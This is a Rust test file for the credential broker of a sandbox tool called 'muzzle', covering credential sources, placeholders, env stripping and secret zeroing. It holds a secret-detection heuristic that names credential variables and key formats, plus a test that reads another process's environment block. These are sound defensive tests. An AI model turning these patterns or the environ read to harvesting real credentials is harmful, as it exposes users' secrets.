//! CRED: model, catalog, sources, agent environment, placeholders, foreign-credential check,
//! substitution, scrubbing and warnings.

mod common;

use std::ffi::OsString;
use std::fs;
use std::io::Write;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use base64::Engine;
use base64::engine::general_purpose::STANDARD;

use common::World;
use sandbox_core::audit::{Event, EventType};
use sandbox_core::cred::broker::{Applied, Broker, BrokerHooks, GateSignal};
use sandbox_core::cred::env::{looks_secret, plan, zero_in_place};
use sandbox_core::cred::placeholder::PlaceholderKey;
use sandbox_core::cred::scrub::{
    ClientVersion, Decoder, Decoding, Framing, StreamScrubber, WsScrubber, plan_response,
    scrub_header_value,
};
use sandbox_core::cred::source::{
    OsStore, Resolver, ResolverHooks, Secret, Unavailable, check_file_source, read_file_source,
    validate,
};
use sandbox_core::cred::warn::{WarnKind, Warner};
use sandbox_core::cred::{
    Credential, HeaderScheme, Inject, Source, credentials, implicit_allows, is_git_smart_http,
    startup_line,
};
use sandbox_core::http::{Request, Transport};
use sandbox_core::policy::builtin::BuiltinProvider;
use sandbox_core::policy::providers::UserFileProvider;
use sandbox_core::policy::resolve::{NoHooks, Resolver as PolicyResolver};
use sandbox_core::policy::{EnvSnapshot, LayerKind, Platform, ResolvedPolicy, WarningsSection};

// ---------------------------------------------------------------------------------------------
// Fixtures

fn resolved(user: &str, env: &[(&str, &str)]) -> ResolvedPolicy {
    let w = World::new();
    w.write_user_config(user);
    let mut ctx = w.ctx();
    ctx.launch_env = EnvSnapshot::from_pairs(env.iter().map(|(k, v)| (*k, *v)));
    PolicyResolver {
        providers: vec![Box::new(BuiltinProvider), Box::new(UserFileProvider)],
    }
    .resolve(&ctx, &mut NoHooks)
    .unwrap()
}

fn creds(user: &str, env: &[(&str, &str)]) -> Vec<Credential> {
    credentials(&resolved(user, env)).unwrap()
}

fn by_name<'a>(c: &'a [Credential], name: &str) -> &'a Credential {
    c.iter()
        .find(|c| c.name == name)
        .unwrap_or_else(|| panic!("no credential {name}"))
}

const GH: &str = "ghp_realrealrealrealrealrealrealrealreal";
const NPM: &str = "npm_realvalue_0123456789";

fn key() -> PlaceholderKey {
    PlaceholderKey::from_bytes([7; 32])
}

#[derive(Default)]
struct Rec {
    events: Mutex<Vec<Event>>,
    signals: Mutex<Vec<GateSignal>>,
    withheld: Mutex<Vec<(String, String)>>,
    registered: Mutex<Vec<(String, Vec<u8>)>>,
}

impl BrokerHooks for Rec {
    fn audit(&self, ev: Event) {
        self.events.lock().unwrap().push(ev);
    }
    fn gate(&self, signal: GateSignal) {
        self.signals.lock().unwrap().push(signal);
    }
}

impl ResolverHooks for Rec {
    fn withheld(&self, credential: &str, reason: &str) {
        self.withheld
            .lock()
            .unwrap()
            .push((credential.into(), reason.into()));
    }
    fn register(&self, credential: &str, value: &[u8]) {
        self.registered
            .lock()
            .unwrap()
            .push((credential.into(), value.to_vec()));
    }
}

impl Rec {
    fn of(&self, ty: EventType) -> Vec<serde_json::Map<String, serde_json::Value>> {
        self.events
            .lock()
            .unwrap()
            .iter()
            .filter(|e| e.ty == ty)
            .map(|e| e.data.clone())
            .collect()
    }
    fn reasons(&self, ty: EventType) -> Vec<String> {
        self.of(ty)
            .iter()
            .filter_map(|d| d.get("reason").and_then(|v| v.as_str()).map(String::from))
            .collect()
    }
}

struct NoStore;
impl OsStore for NoStore {
    fn read(&self, _: &str, _: &str) -> Result<Vec<u8>, String> {
        Err("no store".into())
    }
}

/// A user layer binding `github` (catalog, from env) and `npm`, plus a custom-header credential.
const USER: &str = r#"
[[credentials]]
name = "custom"
source = "env:CUSTOM_KEY"
placeholder_env = ["CUSTOM_KEY"]
destinations = ["api.custom.example"]
inject = { header = "X-Custom-Auth", scheme = "token" }
"#;

fn env() -> Vec<(&'static str, &'static str)> {
    vec![
        ("GITHUB_TOKEN", GH),
        ("NPM_TOKEN", NPM),
        ("CUSTOM_KEY", "custom-real-0123456789"),
        ("ANTHROPIC_API_KEY", "sk-ant-real-0123456789abcdef"),
    ]
}

struct Session {
    rec: Arc<Rec>,
    broker: Broker,
}

fn session_with(user: &str, env: &[(&str, &str)]) -> Session {
    let c = creds(user, env);
    let rec = Arc::new(Rec::default());
    let launch = EnvSnapshot::from_pairs(env.iter().map(|(k, v)| (*k, *v)));
    let resolver = Arc::new(Resolver::start(&c, &launch, Arc::new(NoStore), rec.clone()));
    let broker = Broker::new(c.clone(), &key(), resolver, rec.clone());
    Session { rec, broker }
}

fn session() -> Session {
    session_with(USER, &env())
}

fn ph(name: &str) -> String {
    let c = creds(USER, &env());
    let cr = by_name(&c, name);
    key().placeholder(&cr.name, &cr.prefix)
}

fn auth(req: &Request) -> String {
    String::from_utf8(req.header("authorization").unwrap_or_default().to_vec()).unwrap()
}

// ---------------------------------------------------------------------------------------------
// Model

// @spec CRED-MOD-001
#[test]
fn mod_001_entry_shapes() {
    let c = creds(
        r#"
[[credentials]]
name = "multi"
source = "env:MULTI"
placeholder_env = ["MULTI"]
prefix = "pk_"
destinations = [
  { host = "git.example.com", git_inject = { basic_user = "x-access-token" } },
  { host = "api.example.com", inject = { header = "Authorization", scheme = "bearer" } },
  "cdn.example.com",
]
inject = { header = "X-Api-Key", scheme = "raw" }
"#,
        &[("MULTI", "multi-real-value-123")],
    );
    let m = by_name(&c, "multi");
    assert_eq!(m.source, Source::Env(vec!["MULTI".into()]));
    assert_eq!(m.placeholder_env, vec!["MULTI".to_string()]);
    assert_eq!(m.prefix, "pk_");
    assert_eq!(m.destinations.len(), 3);
    let git = &m.destinations[0];
    assert_eq!(git.host.host, "git.example.com");
    assert_eq!(
        git.git_inject,
        Some(Inject::Basic {
            user: "x-access-token".into()
        })
    );
    assert_eq!(
        m.destinations[1].inject,
        Some(Inject::Header {
            name: "Authorization".into(),
            scheme: HeaderScheme::Bearer
        })
    );
    assert_eq!(
        m.destinations[2].inject,
        Some(Inject::Header {
            name: "X-Api-Key".into(),
            scheme: HeaderScheme::Raw
        }),
        "a string destination takes the credential-level inject"
    );

    let f = creds(
        r#"
[[credentials]]
name = "fromfile"
source = "file:/opt/secrets/token"
destinations = ["a.example.com"]

[[credentials]]
name = "fromstore"
source = "os-store:muzzle/fromstore"
destinations = ["b.example.com"]
"#,
        &[],
    );
    assert_eq!(
        by_name(&f, "fromfile").source,
        Source::File("/opt/secrets/token".into())
    );
    assert_eq!(
        by_name(&f, "fromstore").source,
        Source::OsStore {
            service: "muzzle".into(),
            account: "fromstore".into()
        }
    );
}

// @spec CRED-MOD-002
#[test]
fn mod_002_destinations_are_implicit_allows_and_listed() {
    let c = creds("", &[("GITHUB_TOKEN", GH)]);
    let allows = implicit_allows(&c);
    let hosts: Vec<&str> = allows
        .iter()
        .filter(|(n, _)| n == "github")
        .map(|(_, d)| d.host.as_str())
        .collect();
    assert_eq!(
        hosts,
        [
            "github.com",
            "api.github.com",
            "uploads.github.com",
            "codeload.github.com",
            "raw.githubusercontent.com"
        ]
    );
    let line = startup_line(&c).unwrap();
    assert!(
        line.starts_with("muzzle: credentials: github → github.com, api.github.com"),
        "{line}"
    );
    assert_eq!(startup_line(&[]), None);
}

// @spec CRED-MOD-003
#[test]
fn mod_003_two_injectors_for_one_host_abort() {
    let p = resolved(
        r#"
[[credentials]]
name = "one"
source = "env:ONE"
destinations = ["api.example.com"]
inject = { header = "Authorization", scheme = "bearer" }

[[credentials]]
name = "two"
source = "env:TWO"
destinations = [{ host = "api.example.com", inject = { header = "X-Key", scheme = "raw" } }]
"#,
        &[],
    );
    let e = credentials(&p).unwrap_err();
    assert_eq!(e.spec, "CRED-MOD-003");
    assert!(
        e.message.contains("one") && e.message.contains("two"),
        "{e}"
    );

    // Two credentials on one host, only one injecting: fine.
    let ok = resolved(
        r#"
[[credentials]]
name = "one"
source = "env:ONE"
destinations = ["api.example.com"]
inject = { header = "Authorization", scheme = "bearer" }

[[credentials]]
name = "two"
source = "env:TWO"
destinations = ["api.example.com"]
"#,
        &[],
    );
    assert_eq!(
        credentials(&ok)
            .unwrap()
            .iter()
            .filter(|c| c.name == "one" || c.name == "two")
            .count(),
        2
    );
}

// @spec CRED-MOD-004
#[test]
fn mod_004_prefix_shape() {
    let base = |prefix: &str| {
        format!(
            "[[credentials]]\nname = \"p\"\nsource = \"env:P\"\nprefix = \"{prefix}\"\ndestinations = [\"a.example.com\"]\n"
        )
    };
    common::rejects(LayerKind::User, &base("abcdefghijklmnopq"), "POL-FILE-001");
    common::rejects(LayerKind::User, &base("sk.ant"), "POL-FILE-001");
    common::rejects(LayerKind::User, &base("sk ant"), "POL-FILE-001");
    common::accepts(LayerKind::User, &base("sk-ant-oat01_ABC"));
    common::accepts(LayerKind::User, &base("abcdefghijklmnop"));
}

// ---------------------------------------------------------------------------------------------
// Catalog

// @spec CRED-CAT-001
#[test]
fn cat_001_catalog_entries() {
    let all = [
        ("ANTHROPIC_API_KEY", "sk-ant-real-0123456789"),
        ("ANTHROPIC_AUTH_TOKEN", "auth-token-0123456789"),
        ("CLAUDE_CODE_OAUTH_TOKEN", "sk-ant-oat01-real-0123456789"),
        ("OPENAI_API_KEY", "sk-real-0123456789abcdef"),
        ("GH_TOKEN", GH),
        ("GITLAB_TOKEN", "glpat-real-0123456789"),
        ("NPM_TOKEN", NPM),
        ("HF_TOKEN", "hf_real0123456789abcdef"),
    ];
    let c = creds("", &all);
    let bearer = || {
        Some(Inject::Header {
            name: "Authorization".into(),
            scheme: HeaderScheme::Bearer,
        })
    };
    let hosts = |c: &Credential| {
        c.destinations
            .iter()
            .map(|d| d.host.host.clone())
            .collect::<Vec<_>>()
    };
    for (name, var, prefix) in [
        ("anthropic", "ANTHROPIC_API_KEY", "sk-ant-"),
        ("anthropic-auth", "ANTHROPIC_AUTH_TOKEN", ""),
        ("claude-oauth", "CLAUDE_CODE_OAUTH_TOKEN", "sk-ant-oat01-"),
        ("openai", "OPENAI_API_KEY", "sk-"),
    ] {
        let e = by_name(&c, name);
        assert_eq!(e.source, Source::Env(vec![var.into()]), "{name}");
        assert_eq!(e.placeholder_env, vec![var.to_string()], "{name}");
        assert_eq!(e.prefix, prefix, "{name}");
        assert!(
            e.destinations
                .iter()
                .all(|d| d.inject.is_none() && d.git_inject.is_none()),
            "{name}: no inject"
        );
    }
    assert_eq!(hosts(by_name(&c, "anthropic")), ["api.anthropic.com"]);
    assert_eq!(hosts(by_name(&c, "openai")), ["api.openai.com"]);

    let gh = by_name(&c, "github");
    assert_eq!(
        gh.source,
        Source::Env(vec!["GITHUB_TOKEN".into(), "GH_TOKEN".into()])
    );
    assert_eq!(gh.placeholder_env, ["GITHUB_TOKEN", "GH_TOKEN"]);
    assert_eq!(gh.destinations[0].host.host, "github.com");
    assert_eq!(
        gh.destinations[0].git_inject,
        Some(Inject::Basic {
            user: "x-access-token".into()
        })
    );
    for d in &gh.destinations[1..] {
        assert_eq!(d.inject, bearer(), "{}", d.host.host);
    }
    assert_eq!(
        hosts(gh)[1..],
        [
            "api.github.com",
            "uploads.github.com",
            "codeload.github.com",
            "raw.githubusercontent.com"
        ]
    );

    let gl = by_name(&c, "gitlab");
    assert_eq!(
        gl.destinations[0].git_inject,
        Some(Inject::Basic {
            user: "oauth2".into()
        })
    );
    assert_eq!(
        gl.destinations[0].inject,
        Some(Inject::Header {
            name: "PRIVATE-TOKEN".into(),
            scheme: HeaderScheme::Raw
        })
    );
    assert_eq!(by_name(&c, "npm").destinations[0].inject, bearer());
    assert_eq!(hosts(by_name(&c, "huggingface")), ["huggingface.co"]);

    // Absent variables, absent entries.
    let none = creds("", &[]);
    assert!(none.iter().all(|c| {
        ![
            "anthropic",
            "github",
            "npm",
            "gitlab",
            "openai",
            "huggingface",
        ]
        .contains(&c.name.as_str())
    }));
}

// ---------------------------------------------------------------------------------------------
// Sources

// @spec CRED-SRC-001
#[test]
fn src_001_env_sources_come_from_the_launch_snapshot() {
    // Present in the snapshot, absent from the real process environment.
    let s = session();
    assert!(std::env::var_os("GITHUB_TOKEN").is_none_or(|v| v != GH));
    assert_eq!(
        s.broker.scrub_values("api.github.com", 443)[0].0.expose(),
        GH.as_bytes()
    );
}

fn private_file(dir: &Path, name: &str, content: &[u8], mode: u32) -> PathBuf {
    let p = dir.join(name);
    fs::write(&p, content).unwrap();
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).unwrap();
    p
}

// @spec CRED-SRC-002
#[test]
fn src_002_file_source_checks() {
    let d = tempfile::tempdir().unwrap();
    let dir = fs::canonicalize(d.path()).unwrap();
    let ok = private_file(&dir, "ok", b"value-0123456789", 0o600);
    check_file_source(&ok, &[]).unwrap();

    let e = check_file_source(Path::new("relative/token"), &[]).unwrap_err();
    assert_eq!(e.spec, "CRED-SRC-002");
    assert!(e.message.contains("relative/token"), "{e}");

    let e = check_file_source(&ok, std::slice::from_ref(&dir)).unwrap_err();
    assert!(
        e.message.contains(&ok.display().to_string()),
        "inside a grant: {e}"
    );

    for mode in [0o640, 0o604] {
        let p = private_file(&dir, &format!("m{mode:o}"), b"value-0123456789", mode);
        let e = check_file_source(&p, &[]).unwrap_err();
        assert!(
            e.message.contains(&p.display().to_string()),
            "{mode:o}: {e}"
        );
    }

    let link = dir.join("link");
    std::os::unix::fs::symlink(&ok, &link).unwrap();
    assert!(check_file_source(&link, &[]).is_err(), "symlink");
    // Not owned by the uid: only checkable as root; the implementation compares st_uid.
}

/// An OS store that records which thread reads, and can be slowed down.
struct SlowStore {
    delay: Duration,
    threads: Mutex<Vec<String>>,
    reads: AtomicUsize,
    value: Result<Vec<u8>, String>,
}

impl OsStore for SlowStore {
    fn read(&self, service: &str, account: &str) -> Result<Vec<u8>, String> {
        assert_eq!(
            (service, account),
            ("muzzle", "stored"),
            "service/account passed through (CRED-SRC-005)"
        );
        self.threads
            .lock()
            .unwrap()
            .push(std::thread::current().name().unwrap_or("").to_string());
        self.reads.fetch_add(1, Ordering::SeqCst);
        std::thread::sleep(self.delay);
        self.value.clone()
    }
}

const STORED: &str = r#"
[[credentials]]
name = "stored"
source = "os-store:muzzle/stored"
destinations = ["store.example.com"]
"#;

// @spec CRED-SRC-003, CRED-SRC-005
#[test]
fn src_003_lazy_resolution_on_a_dedicated_thread() {
    let d = tempfile::tempdir().unwrap();
    let dir = fs::canonicalize(d.path()).unwrap();
    let path = dir.join("later");
    let user = format!(
        "{STORED}\n[[credentials]]\nname = \"filed\"\nsource = \"file:{}\"\ndestinations = [\"file.example.com\"]\n",
        path.display()
    );
    let c = creds(&user, &[]);
    let store = Arc::new(SlowStore {
        delay: Duration::ZERO,
        threads: Mutex::new(vec![]),
        reads: AtomicUsize::new(0),
        value: Ok(b"stored-value-123".to_vec()),
    });
    let rec = Arc::new(Rec::default());
    let r = Resolver::start(&c, &EnvSnapshot::default(), store.clone(), rec.clone());
    assert_eq!(store.reads.load(Ordering::SeqCst), 0, "not read at start");
    // The file is created after start: a first-use read finds it.
    private_file(&dir, "later", b"file-value-12345\n", 0o600);
    std::thread::Builder::new()
        .name("proxy-worker".into())
        .spawn(move || {
            assert_eq!(r.get("stored").unwrap().expose(), b"stored-value-123");
            assert_eq!(r.get("filed").unwrap().expose(), b"file-value-12345");
            assert_eq!(r.get("stored").unwrap().expose(), b"stored-value-123");
        })
        .unwrap()
        .join()
        .unwrap();
    let t = store.threads.lock().unwrap().clone();
    assert_eq!(t.len(), 1, "resolved once");
    assert!(
        !t[0].is_empty() && t[0] != "proxy-worker",
        "read on the resolver thread, got {t:?}"
    );
}

// @spec CRED-SRC-004
#[test]
fn src_004_wait_is_bounded_and_resolution_continues() {
    let c = creds(STORED, &[]);
    let store = Arc::new(SlowStore {
        delay: Duration::from_millis(400),
        threads: Mutex::new(vec![]),
        reads: AtomicUsize::new(0),
        value: Ok(b"stored-value-123".to_vec()),
    });
    let rec = Arc::new(Rec::default());
    let r = Resolver::start(&c, &EnvSnapshot::default(), store.clone(), rec.clone())
        .with_wait(Duration::from_millis(100));
    let t0 = Instant::now();
    assert_eq!(r.get("stored").unwrap_err(), Unavailable::Timeout);
    assert!(t0.elapsed() < Duration::from_millis(350));
    assert_eq!(Unavailable::Timeout.reason(), "credential_unavailable");
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(
        r.get("stored").unwrap().expose(),
        b"stored-value-123",
        "the resolution continued"
    );
    assert_eq!(
        store.reads.load(Ordering::SeqCst),
        1,
        "one resolution in flight at a time"
    );
}

// @spec CRED-SRC-006
#[test]
fn src_006_one_trailing_newline_stripped() {
    let d = tempfile::tempdir().unwrap();
    for (content, want) in [
        (&b"value-0123\n"[..], &b"value-0123"[..]),
        (b"value-0123\r\n", b"value-0123"),
        (b"value-0123\n\n", b"value-0123\n"),
        (b"value-0123", b"value-0123"),
    ] {
        let p = private_file(d.path(), "f", content, 0o600);
        assert_eq!(read_file_source(&p).unwrap(), want, "{content:?}");
    }
}

// @spec CRED-SRC-007
#[test]
fn src_007_value_validation() {
    validate(b"12345678").unwrap();
    assert_eq!(validate(b"1234567"), Err(Unavailable::InvalidValue));
    for bad in [
        &b"abcd\x00efgh"[..],
        b"abcd\refgh",
        b"abcd\nefgh",
        b"abcd\x1fefgh",
        b"abcd\x7fefgh",
    ] {
        assert_eq!(validate(bad), Err(Unavailable::InvalidValue), "{bad:?}");
    }
    assert_eq!(Unavailable::InvalidValue.reason(), "invalid_value");
}

// @spec CRED-SRC-008
#[test]
fn src_008_unavailable_for_the_session_and_withheld_once() {
    let d = tempfile::tempdir().unwrap();
    let empty = private_file(d.path(), "empty", b"", 0o600);
    let user = format!(
        "{STORED}\n[[credentials]]\nname = \"emptyfile\"\nsource = \"file:{}\"\ndestinations = [\"e.example.com\"]\n\n[[credentials]]\nname = \"missingenv\"\nsource = \"env:NOT_SET_ANYWHERE\"\ndestinations = [\"m.example.com\"]\n",
        empty.display()
    );
    let c = creds(&user, &[]);
    let store = Arc::new(SlowStore {
        delay: Duration::ZERO,
        threads: Mutex::new(vec![]),
        reads: AtomicUsize::new(0),
        value: Err("user denied".into()),
    });
    let rec = Arc::new(Rec::default());
    let r = Resolver::start(&c, &EnvSnapshot::default(), store.clone(), rec.clone());
    for _ in 0..3 {
        for n in ["stored", "emptyfile", "missingenv"] {
            assert_eq!(
                r.get(n).unwrap_err().reason(),
                "credential_unavailable",
                "{n}"
            );
        }
    }
    assert_eq!(
        store.reads.load(Ordering::SeqCst),
        1,
        "a refusal is final for the session"
    );
    let mut w = rec.withheld.lock().unwrap().clone();
    w.sort();
    assert_eq!(
        w,
        [
            (
                "emptyfile".to_string(),
                "credential_unavailable".to_string()
            ),
            ("missingenv".into(), "credential_unavailable".into()),
            ("stored".into(), "credential_unavailable".into())
        ],
        "cred.withheld once per credential"
    );
}

// @spec CRED-SRC-008
#[test]
fn src_008_denial_names_doctor() {
    assert_eq!(
        sandbox_core::cred::broker::unavailable_body(
            "github",
            "github.com",
            "credential_unavailable"
        ),
        "muzzle: credential github can't be read, so muzzle refuses requests to github.com that need it; run muzzle doctor at a terminal to see why\n"
    );
}

// @spec CRED-SRC-009
#[test]
fn src_009_secret_memory() {
    let s = Secret::new(b"secret-value-123".to_vec());
    assert_eq!(s.expose(), b"secret-value-123");
    assert!(!format!("{s:?}").contains("secret-value"), "never printed");
    let mut lim = libc::rlimit {
        rlim_cur: 0,
        rlim_max: 0,
    };
    unsafe { libc::getrlimit(libc::RLIMIT_MEMLOCK, &mut lim) };
    if lim.rlim_cur >= 4096 {
        assert!(s.locked(), "locked where RLIMIT_MEMLOCK allows");
    }
    // RLIMIT_CORE is checked in a child, which `harden_process` may change.
    let out = std::process::Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "src_009_child",
            "--nocapture",
            "--test-threads=1",
        ])
        .env("CRED_TEST_CHILD", "harden")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
}

#[test]
fn src_009_child() {
    if std::env::var_os("CRED_TEST_CHILD").as_deref() != Some("harden".as_ref()) {
        return;
    }
    sandbox_core::cred::source::harden_process();
    let mut lim = libc::rlimit {
        rlim_cur: 1,
        rlim_max: 1,
    };
    unsafe { libc::getrlimit(libc::RLIMIT_CORE, &mut lim) };
    if cfg!(target_os = "macos") {
        assert_eq!(lim.rlim_cur, 0, "RLIMIT_CORE 0 on macOS");
    }
}

// @spec CRED-AUD-001
#[test]
fn aud_001_registered_before_first_use() {
    let c = creds(STORED, &[]);
    let store = Arc::new(SlowStore {
        delay: Duration::ZERO,
        threads: Mutex::new(vec![]),
        reads: AtomicUsize::new(0),
        value: Ok(b"stored-value-123".to_vec()),
    });
    let rec = Arc::new(Rec::default());
    let r = Resolver::start(&c, &EnvSnapshot::default(), store, rec.clone());
    assert!(
        rec.registered
            .lock()
            .unwrap()
            .iter()
            .all(|(n, _)| n != "stored"),
        "not before resolution"
    );
    r.get("stored").unwrap();
    assert!(
        rec.registered
            .lock()
            .unwrap()
            .contains(&("stored".to_string(), b"stored-value-123".to_vec())),
        "registered by the time the value is handed out"
    );
    // env: sources are registered at start.
    let s = session();
    assert!(
        s.rec
            .registered
            .lock()
            .unwrap()
            .iter()
            .any(|(n, v)| n == "github" && v == GH.as_bytes())
    );
}

// ---------------------------------------------------------------------------------------------
// Agent environment

fn launch(pairs: &[(&str, &str)]) -> EnvSnapshot {
    EnvSnapshot::from_pairs(pairs.iter().map(|(k, v)| (*k, *v)))
}

fn removed(p: &sandbox_core::cred::env::EnvPlan) -> Vec<String> {
    p.remove
        .iter()
        .map(|s| s.to_string_lossy().into_owned())
        .collect()
}

// @spec CRED-ENV-001, CRED-ENV-002, CRED-ENV-005
#[test]
fn env_001_002_005_strip_by_source_and_value_then_placeholders() {
    let e = [
        ("GITHUB_TOKEN", GH),
        (
            "COPY_OF_IT",
            "prefix-ghp_realrealrealrealrealrealrealrealreal-suffix",
        ),
        ("PATH", "/usr/bin"),
        ("HOME", "/home/u"),
    ];
    let c = creds("", &e);
    let p = plan(&launch(&e), &c, &key(), &[]);
    let r = removed(&p);
    assert!(r.contains(&"GITHUB_TOKEN".to_string()), "by source");
    assert!(r.contains(&"COPY_OF_IT".to_string()), "by value");
    assert!(!r.contains(&"PATH".to_string()) && !r.contains(&"HOME".to_string()));
    let gh = by_name(&c, "github");
    let placeholder = key().placeholder("github", &gh.prefix);
    assert!(
        p.set
            .contains(&("GITHUB_TOKEN".to_string(), placeholder.clone()))
    );
    assert!(
        p.set.contains(&("GH_TOKEN".to_string(), placeholder)),
        "every placeholder_env name"
    );
    // `[env] pass` never exempts source and value stripping.
    let p2 = plan(
        &launch(&e),
        &c,
        &key(),
        &["GITHUB_TOKEN".into(), "COPY_OF_IT".into()],
    );
    assert!(removed(&p2).contains(&"COPY_OF_IT".to_string()));
}

// @spec CRED-ENV-003, CRED-ENV-006
#[test]
fn env_003_006_heuristic_with_pass_and_notice() {
    let e = [
        ("STRIPE_SECRET_KEY", "sk_live_xxx"),
        ("DATABASE_URL", "postgres://u:p@h/db"),
        ("KEEP_TOKEN", "x"),
        ("ANTHROPIC_API_KEY", "sk-ant-real-0123456789"),
        ("EDITOR", "vim"),
    ];
    let c = creds("", &e);
    let p = plan(&launch(&e), &c, &key(), &["KEEP_TOKEN".into()]);
    let r = removed(&p);
    assert!(
        r.contains(&"STRIPE_SECRET_KEY".to_string()) && r.contains(&"DATABASE_URL".to_string())
    );
    assert!(!r.contains(&"KEEP_TOKEN".to_string()), "[env] pass");
    assert!(!r.contains(&"EDITOR".to_string()));
    assert!(
        p.set.iter().any(|(k, _)| k == "ANTHROPIC_API_KEY"),
        "a placeholder_env name is replaced, not dropped"
    );
    let mut unbound = p.unbound.clone();
    unbound.sort();
    assert_eq!(unbound, ["DATABASE_URL", "STRIPE_SECRET_KEY"]);
    let n = p.notice().unwrap();
    assert!(
        n.contains("withheld 2 env vars")
            && n.contains("STRIPE_SECRET_KEY")
            && n.contains("DATABASE_URL")
            && n.contains("[env] pass"),
        "{n}"
    );
    assert_eq!(
        plan(&launch(&[("EDITOR", "vim")]), &[], &key(), &[]).notice(),
        None
    );
}

// @spec CRED-ENV-004
#[test]
fn env_004_secret_heuristic() {
    for name in [
        "GITHUB_TOKEN",
        "MY_TOKENS",
        "APP_SECRET",
        "SECRETS_FILE",
        "DB_PASSWORD",
        "X_PASSWD",
        "GPG_PASSPHRASE",
        "AWS_CREDENTIAL",
        "CREDENTIALS_JSON",
        "SERVICE_APIKEY",
        "BASIC_AUTH",
        "STRIPE_KEY",
        "GITLAB_PAT",
        "SENTRY_DSN",
        "token",
        "PGPASSWORD",
        "MYSQL_PWD",
        "REDISCLI_AUTH",
        "DATABASE_URL",
        "GOOGLE_APPLICATION_CREDENTIALS",
    ] {
        assert!(looks_secret(name, b"x"), "{name}");
    }
    for name in [
        "SSH_AUTH_SOCK",
        "XAUTHORITY",
        "GPG_AGENT_INFO",
        "AUTH_SOCK",
        "KEYBOARD",
        "KEY_PATH",
        "PATH",
        "HOME",
        "TOKENIZER_DIR",
        "MONKEY",
    ] {
        assert!(!looks_secret(name, b"/tmp/x"), "{name}");
    }
    for value in [
        &b"https://user:hunter2@db.example.com/x"[..],
        b"ghp_abcdefghijklmnopqrstuvwxyz0123456789",
        b"-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----",
        b"-----BEGIN PRIVATE KEY-----",
    ] {
        assert!(looks_secret("INNOCENT", value), "{value:?}");
    }
    assert!(
        !looks_secret("INNOCENT", b"https://user@db.example.com/x"),
        "userinfo without a password"
    );
}

/// Read a process's environment block as the OS serves it to others.
fn environ_of(pid: i32) -> Vec<u8> {
    #[cfg(target_os = "linux")]
    {
        fs::read(format!("/proc/{pid}/environ")).unwrap()
    }
    #[cfg(target_os = "macos")]
    unsafe {
        let mut mib = [libc::CTL_KERN, libc::KERN_PROCARGS2, pid];
        let mut len: libc::size_t = 0;
        libc::sysctl(
            mib.as_mut_ptr(),
            3,
            std::ptr::null_mut(),
            &mut len,
            std::ptr::null_mut(),
            0,
        );
        let mut buf = vec![0u8; len];
        assert_eq!(
            libc::sysctl(
                mib.as_mut_ptr(),
                3,
                buf.as_mut_ptr().cast(),
                &mut len,
                std::ptr::null_mut(),
                0
            ),
            0
        );
        buf.truncate(len);
        buf
    }
}

fn contains(hay: &[u8], needle: &[u8]) -> bool {
    hay.windows(needle.len()).any(|w| w == needle)
}

const ZERO_SECRET: &str = "zero-me-secret-value-9876543210";

// @spec CRED-ENV-007
#[test]
fn env_007_zeroes_values_in_place() {
    let mut child = std::process::Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "env_007_child",
            "--nocapture",
            "--test-threads=1",
        ])
        .env("CRED_TEST_CHILD", "zero")
        .env("ZERO_TARGET", ZERO_SECRET)
        .env("ZERO_KEEP", "keep-this-value-1234567")
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut out = std::io::BufReader::new(child.stdout.take().unwrap());
    let mut line = String::new();
    while !line.contains("zeroed") {
        line.clear();
        assert!(
            std::io::BufRead::read_line(&mut out, &mut line).unwrap() > 0,
            "child exited early"
        );
    }
    let env = environ_of(child.id() as i32);
    let _ = child.kill();
    let _ = child.wait();
    assert!(
        contains(&env, b"keep-this-value-1234567"),
        "the block is the one the OS serves"
    );
    assert!(
        !contains(&env, ZERO_SECRET.as_bytes()),
        "the stripped value no longer appears"
    );
}

#[test]
fn env_007_child() {
    if std::env::var_os("CRED_TEST_CHILD").as_deref() != Some("zero".as_ref()) {
        return;
    }
    unsafe { zero_in_place(&[OsString::from("ZERO_TARGET")]) };
    println!("zeroed");
    std::io::stdout().flush().unwrap();
    std::thread::sleep(Duration::from_secs(20));
}

// ---------------------------------------------------------------------------------------------
// Placeholders

// @spec CRED-PH-001
#[test]
fn ph_001_format_and_stability() {
    let k = key();
    let p = k.placeholder("github", "");
    let s = p
        .strip_prefix("muzzle_github_")
        .unwrap_or_else(|| panic!("{p}"));
    assert_eq!(s.len(), 22);
    assert!(s.bytes().all(|b| b.is_ascii_alphanumeric()), "{s}");
    assert_eq!(k.placeholder("github", ""), p, "stable");
    assert_ne!(
        k.placeholder("gitlab", ""),
        k.placeholder("github", "").replace("github", "gitlab"),
        "depends on the name"
    );
    assert_ne!(
        PlaceholderKey::from_bytes([8; 32]).placeholder("github", ""),
        p,
        "depends on the key"
    );
    let pre = k.placeholder("anthropic", "sk-ant-");
    assert!(pre.starts_with("sk-ant-muzzle_anthropic_"), "{pre}");
    // 128 bits need 22 base62 digits; different HMAC outputs give different suffixes.
    let many: std::collections::HashSet<String> = (0..200)
        .map(|i| {
            k.placeholder(&format!("c{i}"), "")[..]
                .rsplit('_')
                .next()
                .unwrap()
                .to_string()
        })
        .collect();
    assert_eq!(many.len(), 200);
}

// @spec CRED-PH-002, CRED-PH-003
#[test]
fn ph_002_003_key_file() {
    let d = tempfile::tempdir().unwrap();
    let k1 = PlaceholderKey::load_or_create(d.path()).unwrap();
    let f = d.path().join("cred/placeholder.key");
    assert_eq!(fs::read(&f).unwrap().len(), 32);
    assert_eq!(common::mode(&f), 0o600);
    let k2 = PlaceholderKey::load_or_create(d.path()).unwrap();
    assert_eq!(k1.placeholder("x", ""), k2.placeholder("x", ""));
    let k3 = PlaceholderKey::reset(d.path()).unwrap();
    assert_ne!(k3.placeholder("x", ""), k1.placeholder("x", ""));
    assert_eq!(
        PlaceholderKey::load_or_create(d.path())
            .unwrap()
            .placeholder("x", ""),
        k3.placeholder("x", "")
    );
}

// ---------------------------------------------------------------------------------------------
// Foreign-credential check

fn get(host: &str, target: &str) -> Request {
    Request::new("GET", host, 443, target)
}

